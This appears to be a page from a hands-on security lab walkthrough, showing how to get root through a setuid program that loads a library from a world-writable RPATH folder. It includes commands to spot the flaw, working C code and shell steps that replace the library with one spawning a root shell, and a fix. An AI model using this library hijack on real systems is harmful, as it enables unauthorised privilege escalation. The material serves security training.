# C01 · Station E — library in a writable folder · ★★★☆

> [[Chapter-01-Overview]] · Previous: [[C01-Station-D-Command-Injection]]
> Host: `target-suid` · binary: `/usr/local/bin/report`

`report` is setuid root and loads `libgreet.so` from `/opt/lab/lib`. That folder is writable. `LD_PRELOAD` will not work here: a setuid file makes the loader ignore it. The path baked into the binary still counts.

## Spot it

```bash
ls -l /usr/local/bin/report
ls -ld /opt/lab/lib
readelf -d /usr/local/bin/report | grep RPATH
```

`RPATH` is `/opt/lab/lib`. The directory is mode `0777`.

## Do it

```bash
cat > /tmp/evil.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void pwn(void) {
    setuid(0); setgid(0);
    system("/bin/bash");
}
void greet(void) {}
EOF
rm -f /opt/lab/lib/libgreet.so
gcc -shared -fPIC -o /opt/lab/lib/libgreet.so /tmp/evil.c
/usr/local/bin/report
id
cat /root/flag.txt
```

`greet` must exist or the loader rejects the library. The constructor runs before `main`. `gcc` is on this box.

## Why

The loader trusts `RPATH` even for a setuid binary. You replaced the library the program is built to load. The constructor runs as root.

## Fix

`chmod 755 /opt/lab/lib` and own it as root. Do not point `RPATH` at a directory a user can write.
